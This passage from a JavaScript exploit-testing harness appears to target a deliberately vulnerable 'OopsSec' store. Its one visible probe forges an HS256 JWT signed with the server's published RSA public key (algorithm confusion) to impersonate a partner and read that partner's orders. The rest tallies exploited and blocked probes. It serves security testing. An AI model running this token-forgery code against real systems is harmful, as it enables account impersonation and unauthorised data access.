      }
      // the published RSA public key is served as a PEM; the verifier reuses it as the HMAC secret for alg=HS256
      const pem = await (await http("/.well-known/partner-signing-key.pem")).text();
      if (!/BEGIN PUBLIC KEY/.test(pem)) return { exploited: false, proof: "could not fetch the published partner public key" };
      const forged = forgeHs256(
        { iss: "https://oopssec.store", sub: "SUP-LETTUCE", scope: "orders:read", exp: Math.floor(Date.now() / 1000) + 3600 },
        pem
      );
      const res = await http("/api/partner/orders", { headers: { authorization: `Bearer ${forged}` } });
      const body = await res.text();
      const flag = body.match(FLAG);
      const got = /SUP-LETTUCE/.test(body);
      return {
        exploited: res.status === 200 && (Boolean(flag) || got),
        proof: flag
          ? `an HS256 token signed with the RSA public key was accepted → ${flag[0]}`
          : got
            ? `an HS256 token signed with the public key read another partner's orders`
            : `status ${res.status}, algorithm confusion rejected`,
      };
    },
  },
];

const label = IS_OOPSSEC ? "OopsSec" : "RealSec";
console.log(`# Exploit evidence — TARGET=${TARGET} (${label}) at ${TARGET_URL}\n`);
const rows = [];
for (const p of PROBES) {
  let r;
  try {
    r = await p.run();
  } catch (err) {
    r = { exploited: false, proof: `request error: ${clip(err.message, 80)}` };
  }
  rows.push({ n: p.n, name: p.name, ...r });
  const verdict = r.exploited ? "EXPLOITED" : "BLOCKED";
  console.log(`#${String(p.n).padStart(2)} ${verdict.padEnd(9)} ${p.name}\n          ${r.proof}`);
}
const exploited = rows.filter((r) => r.exploited).length;
console.log(`\n${label}: ${exploited}/${rows.length} exploited, ${rows.length - exploited} blocked.`);
console.log("JSON " + JSON.stringify(rows));
